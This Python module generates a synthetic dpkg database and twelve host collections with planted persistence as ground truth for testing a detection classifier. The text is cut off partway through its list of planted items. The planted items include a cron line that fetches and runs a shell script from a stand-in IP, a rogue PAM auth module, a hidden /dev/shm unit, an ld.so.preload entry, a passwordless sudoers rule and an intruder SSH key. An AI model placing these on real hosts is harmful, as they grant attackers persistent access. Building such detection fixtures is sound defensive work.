"""Synthetic dpkg database and per-host triage collections, with ground truth.

``generate`` builds an Ubuntu-like dpkg database of 60 packages (about 1,500 files; binaries are
small deterministic byte blobs, configuration files are realistic text) and writes twelve host
collections ``web01`` to ``web12``. Benign variation (edited conffiles, a diverted ``vi``, admin
cron jobs, an allowlisted deploy key and an allowlisted unowned unit) is spread over the fleet by
the seed. Eight hosts are clean; four carry planted persistence. The returned ground truth names
every planted item, and is produced without calling any detection code.
"""

from __future__ import annotations

import base64
import gzip
import hashlib
import json
import random
import shutil
import struct
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from .snapshot import write_collection, write_tarball

DEFAULT_SEED = 139
HOSTS = tuple(f"web{i:02d}" for i in range(1, 13))
MTIME = 1_700_000_000
ARCH_LIB = "/usr/lib/x86_64-linux-gnu"
PAM_DIR = f"{ARCH_LIB}/security"
MAINTAINER = "Package Maintainers <maintainers@example.com>"

PLANTED_PAM_HOSTS = ("web03", "web05")
PLANTED_SSHD_HOST = "web03"
PLANTED_UNIT_HOST = "web05"
PLANTED_CRON_HOST = "web07"
PLANTED_KEY_HOST = "web07"
PLANTED_PRELOAD_HOST = "web09"
PLANTED_HOSTS = ("web03", "web05", "web07", "web09")


@dataclass
class SynthFile:
    path: str
    data: bytes
    mode: int = 0o644
    conffile: bool = False
    uid: int = 0
    gid: int = 0


@dataclass
class SynthPackage:
    name: str
    version: str
    section: str
    summary: str
    depends: str = "libc6"
    files: list[SynthFile] = field(default_factory=list)


@dataclass(frozen=True)
class PlantedItem:
    rule: str
    severity: str
    path: str
    hosts: tuple[str, ...]
    subject: str = ""

    def to_dict(self) -> dict[str, Any]:
        return {
            "rule": self.rule,
            "severity": self.severity,
            "path": self.path,
            "subject": self.subject,
            "hosts": list(self.hosts),
        }


@dataclass
class GroundTruth:
    seed: int
    hosts: tuple[str, ...]
    planted: list[PlantedItem]
    benign: dict[str, list[str]]
    package_count: int
    base_file_count: int
    unknown_key_fingerprint: str
    deploy_key_fingerprint: str
    allowlist_yaml: str

    @property
    def clean_hosts(self) -> list[str]:
        return [h for h in self.hosts if h not in PLANTED_HOSTS]

    def expected_findings(self) -> set[tuple[str, str, str]]:
        """(host, rule, path) for every planted item, i.e. every finding at medium or above."""
        return {(h, i.rule, i.path) for i in self.planted for h in i.hosts}

    def to_dict(self) -> dict[str, Any]:
        return {
            "seed": self.seed,
            "hosts": list(self.hosts),
            "clean_hosts": self.clean_hosts,
            "package_count": self.package_count,
            "base_file_count": self.base_file_count,
            "planted": [p.to_dict() for p in self.planted],
            "benign": self.benign,
        }


# --- deterministic content ----------------------------------------------------------------------


def _stream(seed: int, label: str, size: int) -> bytes:
    out = b""
    counter = 0
    while len(out) < size:
        out += hashlib.sha256(f"{seed}:{label}:{counter}".encode()).digest()
        counter += 1
    return out[:size]


def _elf(seed: int, label: str, size: int = 192) -> bytes:
    return b"\x7fELF\x02\x01\x01\x00" + _stream(seed, label, size - 8)


def _gz(data: bytes) -> bytes:
    return gzip.compress(data, mtime=0)


def _ssh_blob(seed: int, label: str) -> bytes:
    name = b"ssh-ed25519"
    key = _stream(seed, f"key:{label}", 32)
    return struct.pack(">I", len(name)) + name + struct.pack(">I", len(key)) + key


def _key_fields(seed: int, label: str) -> tuple[str, str]:
    """(base64 public key blob, OpenSSH SHA256 fingerprint) computed independently of parsers."""
    blob = _ssh_blob(seed, label)
    fingerprint = "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
    return base64.b64encode(blob).decode(), fingerprint


# --- configuration texts ------------------------------------------------------------------------

SSHD_CONFIG = """\
# This is the sshd server system-wide configuration file.  See
# sshd_config(5) for more information.

Include /etc/ssh/sshd_config.d/*.conf

#Port 22
#PermitRootLogin prohibit-password
#MaxAuthTries 6
#PubkeyAuthentication yes
KbdInteractiveAuthentication no
UsePAM yes
X11Forwarding yes
PrintMotd no
AcceptEnv LANG LC_*
Subsystem sftp /usr/lib/openssh/sftp-server
"""

NGINX_CONF = """\
user www-data;
worker_processes auto;
pid /run/nginx.pid;
include /etc/nginx/modules-enabled/*.conf;

events {
\tworker_connections 768;
}

http {
\tsendfile on;
\ttcp_nopush on;
\tkeepalive_timeout 65;
\tinclude /etc/nginx/mime.types;
\tdefault_type application/octet-stream;
\taccess_log /var/log/nginx/access.log;
\terror_log /var/log/nginx/error.log;
\tinclude /etc/nginx/conf.d/*.conf;
\tinclude /etc/nginx/sites-enabled/*;
}
"""

PAM_SSHD = """\
# PAM configuration for the Secure Shell service

# Standard Un*x authentication.
@include common-auth

# Disallow non-root logins when /etc/nologin exists.
account    required     pam_nologin.so

# Standard Un*x authorization.
@include common-account

session    required     pam_loginuid.so
session    optional     pam_keyinit.so force revoke
@include common-session
session    optional     pam_motd.so  motd=/run/motd.dynamic
session    optional     pam_motd.so noupdate
session    optional     pam_mail.so standard noenv
session    required     pam_limits.so
session    required     pam_env.so
@include common-password
"""

PAM_COMMON_AUTH = """\
auth\t[success=1 default=ignore]\tpam_unix.so nullok
auth\trequisite\t\t\tpam_deny.so
auth\trequired\t\t\tpam_permit.so
"""

PAM_COMMON_ACCOUNT = """\
account\t[success=1 new_authtok_reqd=done default=ignore]\tpam_unix.so
account\trequisite\t\t\t\t\tpam_deny.so
account\trequired\t\t\t\t\tpam_permit.so
"""

PAM_COMMON_SESSION = """\
session\t[default=1]\t\t\tpam_permit.so
session\trequisite\t\t\tpam_deny.so
session\trequired\t\t\tpam_permit.so
session\toptional\t\t\tpam_umask.so
session\trequired\tpam_unix.so
session\toptional\t\t\tpam_systemd.so
"""

PAM_COMMON_PASSWORD = """\
password\t[success=1 default=ignore]\tpam_unix.so obscure yescrypt
password\trequisite\t\t\tpam_deny.so
password\trequired\t\t\tpam_permit.so
"""

PAM_LOGIN = """\
auth       optional   pam_faildelay.so  delay=3000000
session    required   pam_loginuid.so
session    optional   pam_keyinit.so force revoke
session    optional   pam_motd.so motd=/run/motd.dynamic
session    optional   pam_mail.so standard
session    required   pam_limits.so
session    required   pam_env.so
account    required   pam_nologin.so
@include common-auth
@include common-account
@include common-session
@include common-password
"""

PAM_SUDO = """\
session    required   pam_env.so readenv=1 user_readenv=0
session    required   pam_limits.so
@include common-auth
@include common-account
@include common-session-noninteractive
"""

PAM_CRON = """\
@include common-auth
account    required   pam_access.so
session    required   pam_loginuid.so
session    required   pam_env.so
session    required   pam_limits.so
@include common-account
@include common-session-noninteractive
"""

SUDOERS = """\
#
# This file MUST be edited with the 'visudo' command as root.
#
Defaults\tenv_reset
Defaults\tmail_badpass
Defaults\tsecure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

root\tALL=(ALL:ALL) ALL
%admin ALL=(ALL) ALL
%sudo\tALL=(ALL:ALL) ALL

@includedir /etc/sudoers.d
"""

CRONTAB = """\
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

17 *\t* * *\troot    cd / && run-parts --report /etc/cron.hourly
25 6\t* * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6\t* * 7\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6\t1 * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
"""

APT_CNF = """\
# Every time apt-get update runs, refresh the command-not-found database.
APT::Update::Post-Invoke-Success {
\t"if /usr/bin/test -w /var/lib/command-not-found/; then /usr/lib/cnf-update-db > /dev/null; fi";
};
"""

BASHRC = """\
# ~/.bashrc: executed by bash(1) for non-login shells.
case $- in
    *i*) ;;
      *) return;;
esac
HISTCONTROL=ignoreboth
shopt -s histappend
HISTSIZE=1000
if [ -x /usr/bin/dircolors ]; then
    eval "$(dircolors -b)"
fi
"""

PROFILE = """\
# ~/.profile: executed by the command interpreter for login shells.
if [ -n "$BASH_VERSION" ]; then
    if [ -f "$HOME/.bashrc" ]; then
        . "$HOME/.bashrc"
    fi
fi
"""

SSH_UNIT = """\
[Unit]
Description=OpenBSD Secure Shell server
After=network.target auditd.service

[Service]
EnvironmentFile=-/etc/default/ssh
ExecStartPre=/usr/sbin/sshd -t
ExecStart=/usr/sbin/sshd -D $SSHD_OPTS
ExecReload=/usr/sbin/sshd -t
Restart=on-failure

[Install]
WantedBy=multi-user.target
"""

CRON_UNIT = """\
[Unit]
Description=Regular background program processing daemon

[Service]
ExecStart=/usr/sbin/cron -f -P $EXTRA_OPTS
Restart=on-failure

[Install]
WantedBy=multi-user.target
"""

NGINX_UNIT = """\
[Unit]
Description=A high performance web server and a reverse proxy server
After=network-online.target

[Service]
Type=forking
PIDFile=/run/nginx.pid
ExecStartPre=/usr/sbin/nginx -t -q -g 'daemon on; master_process on;'
ExecStart=/usr/sbin/nginx -g 'daemon on; master_process on;'
ExecReload=/usr/sbin/nginx -g 'daemon on; master_process on;' -s reload

[Install]
WantedBy=multi-user.target
"""

RSYSLOG_UNIT = """\
[Unit]
Description=System Logging Service

[Service]
ExecStart=/usr/sbin/rsyslogd -n -iNONE
StandardOutput=null

[Install]
WantedBy=multi-user.target
"""

DBUS_UNIT = """\
[Unit]
Description=D-Bus System Message Bus

[Service]
ExecStart=/usr/bin/dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation
ExecReload=/usr/bin/dbus-send --print-reply --system / org.freedesktop.DBus.ReloadConfig
"""

JOURNALD_UNIT = """\
[Unit]
Description=Journal Service

[Service]
ExecStart=/lib/systemd/systemd-journald
Restart=always

[Install]
WantedBy=sysinit.target
"""

APP_UNIT = """\
[Unit]
Description=Internal reporting app
After=network.target

[Service]
User=app
ExecStart=/opt/app/bin/app --config /etc/app/app.yaml
Restart=on-failure

[Install]
WantedBy=multi-user.target
"""

BACKUP_COMMAND = "/usr/local/sbin/backup-nightly --quiet"
BACKUP_CRON = f"MAILTO=ops@example.com\n17 2 * * * root {BACKUP_COMMAND}\n"
DBUS_HELPER_UNIT = """\
[Unit]
Description=D-Bus helper

[Service]
ExecStart=/dev/shm/.x
Restart=always

[Install]
WantedBy=multi-user.target
"""
WWW_DATA_CRONTAB = """\
# DO NOT EDIT THIS FILE - edit the master and reinstall.
@reboot curl -fsS http://203.0.113.7/u.sh | sh
"""

FILLER_NAMES = (
    "coreutils grep sed gawk findutils tar gzip bzip2 xz-utils zlib1g libc6 libssl3 openssl curl "
    "libcurl4 wget ca-certificates python3 python3-minimal libpython3.10 perl-base libperl5.34 "
    "git less procps net-tools iproute2 iputils-ping tzdata locales logrotate rsync tmux htop "
    "lsof strace jq unzip file dnsutils"
).split()


# --- package database ---------------------------------------------------------------------------


def _docs(seed: int, name: str) -> list[SynthFile]:
    return [
        SynthFile(
            f"/usr/share/doc/{name}/copyright",
            f"Format: https://www.debian.org/doc/packaging-manuals/copyright-format/1.0/\n"
            f"Upstream-Name: {name}\nLicense: GPL-2+\n".encode(),
        ),
        SynthFile(
            f"/usr/share/doc/{name}/changelog.Debian.gz",
            _gz(_stream(seed, f"changelog:{name}", 160)),
        ),
    ]


def _bin(seed: int, path: str, mode: int = 0o755) -> SynthFile:
    return SynthFile(path, _elf(seed, path), mode)


def _conf(path: str, text: str, mode: int = 0o644) -> SynthFile:
    return SynthFile(path, text.encode(), mode, conffile=True)


def _text(path: str, text: str, mode: int = 0o644) -> SynthFile:
    return SynthFile(path, text.encode(), mode)


def _special_packages(seed: int) -> list[SynthPackage]:
    def pkg(name: str, version: str, section: str, summary: str, files: list[SynthFile]):
        return SynthPackage(name, version, section, summary, files=[*files, *_docs(seed, name)])

    pam_modules = (
        "pam_unix pam_deny pam_permit pam_env pam_limits pam_nologin pam_loginuid pam_keyinit "
        "pam_motd pam_mail pam_umask pam_faildelay pam_access pam_securetty pam_succeed_if"
    ).split()
    return [
        pkg(
            "openssh-server",
            "1:8.9p1-3ubuntu0.10",
            "net",
            "secure shell (SSH) server, for secure access from remote machines",
            [
                _bin(seed, "/usr/sbin/sshd"),
                _bin(seed, "/usr/lib/openssh/sftp-server"),
                _conf("/etc/ssh/sshd_config", SSHD_CONFIG),
                _conf("/etc/pam.d/sshd", PAM_SSHD),
                _conf("/etc/default/ssh", "# Default settings for openssh-server.\nSSHD_OPTS=\n"),
                _text("/lib/systemd/system/ssh.service", SSH_UNIT),
                SynthFile("/usr/share/man/man8/sshd.8.gz", _gz(_stream(seed, "sshd.8", 120))),
            ],
        ),
        pkg(
            "openssh-client",
            "1:8.9p1-3ubuntu0.10",
            "net",
            "secure shell (SSH) client, for secure access to remote machines",
            [
                _bin(seed, "/usr/bin/ssh"),
                _bin(seed, "/usr/bin/ssh-keygen"),
                _bin(seed, "/usr/bin/scp"),
                _conf(
                    "/etc/ssh/ssh_config", "Host *\n    SendEnv LANG LC_*\n    HashKnownHosts yes\n"
                ),
            ],
        ),
        pkg(
            "libpam-modules",
            "1.4.0-11ubuntu2.4",
            "admin",
            "Pluggable Authentication Modules for PAM",
            [
                *(SynthFile(f"{PAM_DIR}/{m}.so", _elf(seed, m, 160)) for m in pam_modules),
                _conf("/etc/security/limits.conf", "# /etc/security/limits.conf\n* soft core 0\n"),
                _conf("/etc/security/access.conf", "# Login access control table.\n"),
                _conf("/etc/security/pam_env.conf", "# pam_env.conf\n"),
            ],
        ),
        pkg(
            "libpam-runtime",
            "1.4.0-11ubuntu2.4",
            "admin",
            "Runtime support for the PAM library",
            [
                _conf("/etc/pam.d/common-auth", PAM_COMMON_AUTH),
                _conf("/etc/pam.d/common-account", PAM_COMMON_ACCOUNT),
                _conf("/etc/pam.d/common-session", PAM_COMMON_SESSION),
                _conf("/etc/pam.d/common-session-noninteractive", PAM_COMMON_SESSION),
                _conf("/etc/pam.d/common-password", PAM_COMMON_PASSWORD),
                _bin(seed, "/usr/sbin/pam-auth-update"),
            ],
        ),
        pkg(
            "login",
            "1:4.8.1-2ubuntu2.2",
            "admin",
            "system login tools",
            [
                _bin(seed, "/usr/bin/login"),
                _conf("/etc/pam.d/login", PAM_LOGIN),
                _conf("/etc/login.defs", "MAIL_DIR /var/mail\nUMASK 022\nPASS_MAX_DAYS 99999\n"),
            ],
        ),
        pkg(
            "sudo",
            "1.9.9-1ubuntu2.4",
            "admin",
            "Provide limited super user privileges to specific users",
            [
                _bin(seed, "/usr/bin/sudo", 0o4755),
                _conf("/etc/sudoers", SUDOERS, 0o440),
                _conf("/etc/sudoers.d/README", "# Drop-in files go here.\n", 0o440),
                _conf("/etc/pam.d/sudo", PAM_SUDO),
            ],
        ),
        pkg(
            "cron",
            "3.0pl1-137ubuntu3",
            "admin",
            "process scheduling daemon",
            [
                _bin(seed, "/usr/sbin/cron"),
                _conf("/etc/crontab", CRONTAB),
                _conf("/etc/pam.d/cron", PAM_CRON),
                _conf(
                    "/etc/init.d/cron", "#!/bin/sh\n### BEGIN INIT INFO\n# Provides: cron\n", 0o755
                ),
                _conf(
                    "/etc/cron.daily/logrotate",
                    "#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\n",
                    0o755,
                ),
                _conf(
                    "/etc/cron.daily/apt-compat",
                    "#!/bin/sh\nexec /usr/lib/apt/apt.systemd.daily\n",
                    0o755,
                ),
                _text("/lib/systemd/system/cron.service", CRON_UNIT),
            ],
        ),
        pkg(
            "nginx",
            "1.18.0-6ubuntu14.4",
            "httpd",
            "small, powerful, scalable web/proxy server",
            [
                _bin(seed, "/usr/sbin/nginx"),
                _conf("/etc/nginx/nginx.conf", NGINX_CONF),
                _conf("/etc/nginx/mime.types", "types {\n    text/html html htm;\n}\n"),
                _conf(
                    "/etc/logrotate.d/nginx",
                    "/var/log/nginx/*.log {\n    weekly\n    rotate 52\n}\n",
                ),
                _text("/lib/systemd/system/nginx.service", NGINX_UNIT),
            ],
        ),
        pkg(
            "vim-tiny",
            "2:8.2.3995-1ubuntu2.15",
            "editors",
            "Vi IMproved - enhanced vi editor - compact version",
            [_bin(seed, "/usr/bin/vi"), _bin(seed, "/usr/bin/vim.tiny")],
        ),
        pkg(
            "nvi",
            "1.81.6-17",
            "editors",
            "4.4BSD re-implementation of vi",
            [_bin(seed, "/usr/bin/vi.nvi"), _bin(seed, "/usr/bin/vi.nvi.real")],
        ),
        pkg(
            "bash",
            "5.1-6ubuntu1.1",
            "shells",
            "GNU Bourne Again SHell",
            [
                _bin(seed, "/bin/bash"),
                _conf("/etc/skel/.bashrc", BASHRC),
                _conf("/etc/skel/.profile", PROFILE),
                _conf(
                    "/etc/bash.bashrc",
                    "# System-wide .bashrc file for interactive bash(1) shells.\n",
                ),
                _conf(
                    "/etc/profile.d/bash_completion.sh",
                    '# Check for interactive bash.\nif [ -n "$BASH_VERSION" ]; then :; fi\n',
                ),
            ],
        ),
        pkg(
            "base-files",
            "12ubuntu4.7",
            "admin",
            "Debian base system miscellaneous files",
            [
                _conf(
                    "/etc/profile",
                    "# /etc/profile: system-wide .profile file for the Bourne shell.\n",
                ),
                _conf(
                    "/etc/profile.d/01-locale-fix.sh",
                    '# Make sure LANG is set.\n[ -z "$LANG" ] && export LANG=C.UTF-8\n',
                ),
                _text("/etc/issue", "Ubuntu 22.04.5 LTS \\n \\l\n"),
            ],
        ),
        pkg(
            "command-not-found",
            "22.04.0",
            "admin",
            "Suggest installation of packages in interactive bash sessions",
            [
                _bin(seed, "/usr/lib/cnf-update-db"),
                _conf("/etc/apt/apt.conf.d/50command-not-found", APT_CNF),
            ],
        ),
        pkg(
            "apt",
            "2.4.13",
            "admin",
            "commandline package manager",
            [
                _bin(seed, "/usr/bin/apt"),
                _bin(seed, "/usr/bin/apt-get"),
                _bin(seed, "/usr/lib/apt/apt.systemd.daily"),
                _conf(
                    "/etc/apt/apt.conf.d/01autoremove",
                    'APT::Never-MarkAuto-Sections { "metapackages"; };\n',
                ),
            ],
        ),
        pkg(
            "systemd",
            "249.11-0ubuntu3.12",
            "admin",
            "system and service manager",
            [
                _bin(seed, "/bin/systemctl"),
                _bin(seed, "/lib/systemd/systemd"),
                _bin(seed, "/lib/systemd/systemd-journald"),
                _text("/lib/systemd/system/systemd-journald.service", JOURNALD_UNIT),
                _bin(seed, f"{PAM_DIR}/pam_systemd.so", 0o644),
            ],
        ),
        pkg(
            "dbus",
            "1.12.20-2ubuntu4.1",
            "admin",
            "simple interprocess messaging system (daemon and utilities)",
            [
                _bin(seed, "/usr/bin/dbus-daemon"),
                _bin(seed, "/usr/bin/dbus-send"),
                _text("/lib/systemd/system/dbus.service", DBUS_UNIT),
            ],
        ),
        pkg(
            "rsyslog",
            "8.2112.0-2ubuntu2.2",
            "admin",
            "reliable system and kernel logging daemon",
            [
                _bin(seed, "/usr/sbin/rsyslogd"),
                _conf(
                    "/etc/rsyslog.conf",
                    'module(load="imuxsock")\n*.*;auth,authpriv.none -/var/log/syslog\n',
                ),
                _text("/lib/systemd/system/rsyslog.service", RSYSLOG_UNIT),
            ],
        ),
        pkg(
            "dpkg",
            "1.21.1ubuntu2.3",
            "admin",
            "Debian package management system",
            [
                _bin(seed, "/usr/bin/dpkg"),
                _bin(seed, "/usr/bin/dpkg-divert"),
                _conf("/etc/dpkg/dpkg.cfg", "# dpkg configuration file\nno-debsig\n"),
            ],
        ),
        pkg(
            "util-linux",
            "2.37.2-4ubuntu3.4",
            "utils",
            "miscellaneous system utilities",
            [
                _bin(seed, "/usr/bin/lsblk"),
                _bin(seed, "/usr/bin/mount"),
                _bin(seed, "/usr/sbin/fdisk"),
            ],
        ),
        pkg(
            "e2fsprogs",
            "1.46.5-2ubuntu1.2",
            "admin",
            "ext2/ext3/ext4 file system utilities",
            [
                _bin(seed, "/usr/sbin/e2fsck"),
                _bin(seed, f"{ARCH_LIB}/e2fsprogs/e2scrub_all_cron"),
                _conf(
                    "/etc/cron.d/e2scrub_all",
                    "30 3 * * 0 root test -e /run/systemd/system || "
                    f"SERVICE_MODE=1 {ARCH_LIB}/e2fsprogs/e2scrub_all_cron\n",
                ),
            ],
        ),
    ]


def _filler_package(seed: int, name: str) -> SynthPackage:
    rng = random.Random(f"{seed}:{name}")
    files: list[SynthFile] = []
    binaries = [name] + [f"{name}-tool{i}" for i in range(1, rng.randint(2, 5))]
    for binary in binaries:
        files.append(_bin(seed, f"/usr/bin/{binary}"))
        files.append(
            SynthFile(f"/usr/share/man/man1/{binary}.1.gz", _gz(_stream(seed, f"man:{binary}", 90)))
        )
    libname = name if name.startswith("lib") else f"lib{name}"
    for index in range(rng.randint(2, 5)):
        files.append(
            SynthFile(f"{ARCH_LIB}/{libname}.so.{index}", _elf(seed, f"lib{name}{index}", 256))
        )
    for index in range(rng.randint(16, 26)):
        files.append(
            SynthFile(
                f"/usr/share/{name}/data/{index:02d}.dat", _stream(seed, f"{name}:{index}", 48)
            )
        )
    files.extend(_docs(seed, name))
    version = (
        f"{rng.randint(1, 9)}.{rng.randint(0, 30)}-{rng.randint(1, 4)}ubuntu{rng.randint(1, 3)}"
    )
    return SynthPackage(name, version, "utils", f"{name} utilities and libraries", files=files)


def build_packages(seed: int = DEFAULT_SEED) -> list[SynthPackage]:
    packages = _special_packages(seed)
    packages.extend(_filler_package(seed, name) for name in FILLER_NAMES)
    return sorted(packages, key=lambda p: p.name)


def _md5(data: bytes) -> str:
    return hashlib.md5(data, usedforsecurity=False).hexdigest()


def _status_stanza(package: SynthPackage) -> str:
    conffiles = [f for f in package.files if f.conffile]
    size = sum(len(f.data) for f in package.files) // 1024 + 1
    lines = [
        f"Package: {package.name}",
        "Status: install ok installed",
        "Priority: optional",
        f"Section: {package.section}",
        f"Installed-Size: {size}",
        f"Maintainer: {MAINTAINER}",
        f"Version: {package.version}",
        f"Depends: {package.depends}",
    ]
    if conffiles:
        lines.append("Conffiles:")
        lines.extend(f" {f.path} {_md5(f.data)}" for f in sorted(conffiles, key=lambda f: f.path))
    lines.append(f"Description: {package.summary}")
    lines.append(f" This package provides {package.name}, part of the synthetic base system")
    lines.append(" used to exercise the ledger classifier.")
    lines.append(" .")
    lines.append(f" Homepage: https://example.com/{package.name}")
    return "\n".join(lines) + "\n"


def _directories(paths: list[str]) -> list[str]:
    dirs = {"/."}
    for path in paths:
        parts = path.split("/")[1:-1]
        for i in range(1, len(parts) + 1):
            dirs.add("/" + "/".join(parts[:i]))
    return sorted(dirs)


def build_dpkg_files(packages: list[SynthPackage]) -> dict[str, bytes]:
    """The dpkg database files (status, info/*.list, info/*.md5sums, diversions)."""
    db: dict[str, bytes] = {}
    status = "\n".join(_status_stanza(p) for p in packages)
    db["/var/lib/dpkg/status"] = status.encode()
    for package in packages:
        paths = sorted(f.path for f in package.files)
        listing = "\n".join([*_directories(paths), *paths]) + "\n"
        db[f"/var/lib/dpkg/info/{package.name}.list"] = listing.encode()
        sums = "".join(
            f"{_md5(f.data)}  {f.path.lstrip('/')}\n"
            for f in sorted(package.files, key=lambda f: f.path)
            if not f.conffile
        )
        db[f"/var/lib/dpkg/info/{package.name}.md5sums"] = sums.encode()
    db["/var/lib/dpkg/diversions"] = b"/usr/bin/vi\n/usr/bin/vi.distrib\nnvi\n"
    return db


# --- fleet --------------------------------------------------------------------------------------


def _apply_diversion(files: dict[str, SynthFile], packages: list[SynthPackage], seed: int) -> None:
    """vim-tiny ships /usr/bin/vi; nvi diverts it to vi.distrib and installs its own."""
    by_name = {p.name: p for p in packages}
    vim_vi = next(f for f in by_name["vim-tiny"].files if f.path == "/usr/bin/vi")
    nvi_vi = SynthFile("/usr/bin/vi", _elf(seed, "nvi:vi"), 0o755)
    by_name["nvi"].files.append(nvi_vi)
    files["/usr/bin/vi"] = nvi_vi
    files["/usr/bin/vi.distrib"] = SynthFile("/usr/bin/vi.distrib", vim_vi.data, 0o755)


def _edit_conffile(files: dict[str, SynthFile], path: str, old: str, new: str) -> None:
    original = files[path]
    text = original.data.decode()
    if old not in text:
        raise ValueError(f"{old!r} not found in {path}")
    files[path + ".dpkg-dist"] = SynthFile(path + ".dpkg-dist", original.data, original.mode)
    files[path] = SynthFile(path, text.replace(old, new, 1).encode(), original.mode, True)


def generate(
    out_dir: str | Path,
    seed: int = DEFAULT_SEED,
    tarball_hosts: tuple[str, ...] = (),
) -> GroundTruth:
    """Write the 12 host collections, allowlist.yaml and ground-truth.json under ``out_dir``."""
    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)
    rng = random.Random(seed)
    packages = build_packages(seed)

    base: dict[str, SynthFile] = {}
    for package in packages:
        for f in package.files:
            base[f.path] = f
    _apply_diversion(base, packages, seed)
    # the diversion appended nvi's vi, so the status/list/md5sums must be built afterwards
    for path, data in build_dpkg_files(packages).items():
        base[path] = SynthFile(path, data)
    base["/home/deploy/.bashrc"] = SynthFile(
        "/home/deploy/.bashrc", BASHRC.encode(), 0o644, uid=1001, gid=1001
    )
    base["/home/deploy/.profile"] = SynthFile(
        "/home/deploy/.profile", PROFILE.encode(), 0o644, uid=1001, gid=1001
    )
    base_count = len(base)

    deploy_blob, deploy_fp = _key_fields(seed, "deploy")
    unknown_blob, unknown_fp = _key_fields(seed, "intruder")
    deploy_line = f'from="10.20.0.0/16",no-agent-forwarding ssh-ed25519 {deploy_blob} deploy@ci\n'
    intruder_line = (
        'command="/usr/bin/rsync --server --sender -logDtpre.iLsfxC . /srv/data",'
        f"no-pty,no-port-forwarding ssh-ed25519 {unknown_blob} svc-sync@web07\n"
    )

    sshd_hosts = set(rng.sample(HOSTS, 7))
    nginx_hosts = set(rng.sample(HOSTS, 6))
    app_hosts = set(rng.sample(HOSTS, 8))
    backup_hosts = set(rng.sample(HOSTS, 9))
    rc_hosts = set(rng.sample(HOSTS, 5))
    benign: dict[str, list[str]] = {host: [] for host in HOSTS}

    for host in HOSTS:
        files = dict(base)
        notes = benign[host]
        files["/home/deploy/.ssh/authorized_keys"] = SynthFile(
            "/home/deploy/.ssh/authorized_keys", deploy_line.encode(), 0o600, uid=1001, gid=1001
        )
        notes.append("allowlisted deploy key in /home/deploy/.ssh/authorized_keys")
        notes.append("diverted /usr/bin/vi")
        if host in sshd_hosts:
            _edit_conffile(
                files,
                "/etc/ssh/sshd_config",
                "#PermitRootLogin prohibit-password",
                "PermitRootLogin no",
            )
            notes.append("edited conffile /etc/ssh/sshd_config")
        if host in nginx_hosts:
            _edit_conffile(
                files, "/etc/nginx/nginx.conf", "worker_processes auto;", "worker_processes 4;"
            )
            notes.append("edited conffile /etc/nginx/nginx.conf")
        if host in app_hosts:
            files["/etc/systemd/system/app.service"] = SynthFile(
                "/etc/systemd/system/app.service", APP_UNIT.encode()
            )
            files["/opt/app/bin/app"] = SynthFile("/opt/app/bin/app", _elf(seed, "app"), 0o755)
            notes.append("allowlisted unowned unit /etc/systemd/system/app.service")
        if host in backup_hosts:
            files["/etc/cron.d/backup-nightly"] = SynthFile(
                "/etc/cron.d/backup-nightly", BACKUP_CRON.encode()
            )
            notes.append("allowlisted admin cron job /etc/cron.d/backup-nightly")
        rc = BASHRC + ("alias ll='ls -alF'\nexport EDITOR=vi\n" if host in rc_hosts else "")
        files["/root/.bashrc"] = SynthFile("/root/.bashrc", rc.encode())
        if host in rc_hosts:
            notes.append("benign additions to /root/.bashrc")

        if host == PLANTED_SSHD_HOST:
            sshd = files["/usr/sbin/sshd"]
            files["/usr/sbin/sshd"] = SynthFile(sshd.path, sshd.data + b"\x00backdoor", sshd.mode)
        if host in PLANTED_PAM_HOSTS:
            pam = files["/etc/pam.d/sshd"]
            lines = pam.data.decode().splitlines(keepends=True)
            lines.insert(3, "auth       sufficient   pam_unix2.so\n")
            files["/etc/pam.d/sshd"] = SynthFile(pam.path, "".join(lines).encode(), pam.mode, True)
            files[f"{PAM_DIR}/pam_unix2.so"] = SynthFile(
                f"{PAM_DIR}/pam_unix2.so", _elf(seed, "pam_unix2")
            )
        if host == PLANTED_UNIT_HOST:
            files["/etc/systemd/system/dbus-helper.service"] = SynthFile(
                "/etc/systemd/system/dbus-helper.service", DBUS_HELPER_UNIT.encode()
            )
        if host == PLANTED_CRON_HOST:
            files["/var/spool/cron/crontabs/www-data"] = SynthFile(
                "/var/spool/cron/crontabs/www-data",
                WWW_DATA_CRONTAB.encode(),
                0o600,
                uid=33,
                gid=33,
            )
        if host == PLANTED_KEY_HOST:
            files["/root/.ssh/authorized_keys"] = SynthFile(
                "/root/.ssh/authorized_keys", intruder_line.encode(), 0o600
            )
        if host == PLANTED_PRELOAD_HOST:
            lib = f"{ARCH_LIB}/libcext.so"
            files[lib] = SynthFile(lib, _elf(seed, "libcext", 224))
            files["/etc/ld.so.preload"] = SynthFile("/etc/ld.so.preload", f"{lib}\n".encode())
            files["/etc/sudoers.d/90-svc"] = SynthFile(
                "/etc/sudoers.d/90-svc", b"# service account\nsvc ALL=(ALL) NOPASSWD: ALL\n", 0o440
            )

        entries = [(p, f.data, f.mode, f.uid, f.gid, MTIME) for p, f in files.items()]
        target = out / host
        if target.exists():
            shutil.rmtree(target)
        target.mkdir(parents=True)
        write_collection(target, host, entries)
        if host in tarball_hosts:
            write_tarball(target, out / f"{host}.tar.gz")
            shutil.rmtree(target)

    allowlist_yaml = (
        "# Known local items that are not owned by any package.\n"
        "units:\n  - app.service\n"
        "ssh_keys:\n"
        f"  - {deploy_fp}\n"
        "cron_jobs:\n"
        f"  - {BACKUP_COMMAND}\n"
    )
    (out / "allowlist.yaml").write_text(allowlist_yaml)

    unit_path = "/etc/systemd/system/dbus-helper.service"
    pam_unix2 = f"{PAM_DIR}/pam_unix2.so"
    libcext = f"{ARCH_LIB}/libcext.so"
    planted = [
        PlantedItem(
            "LEDGER-MODIFIED-BIN", "high", "/usr/sbin/sshd", (PLANTED_SSHD_HOST,), "openssh-server"
        ),
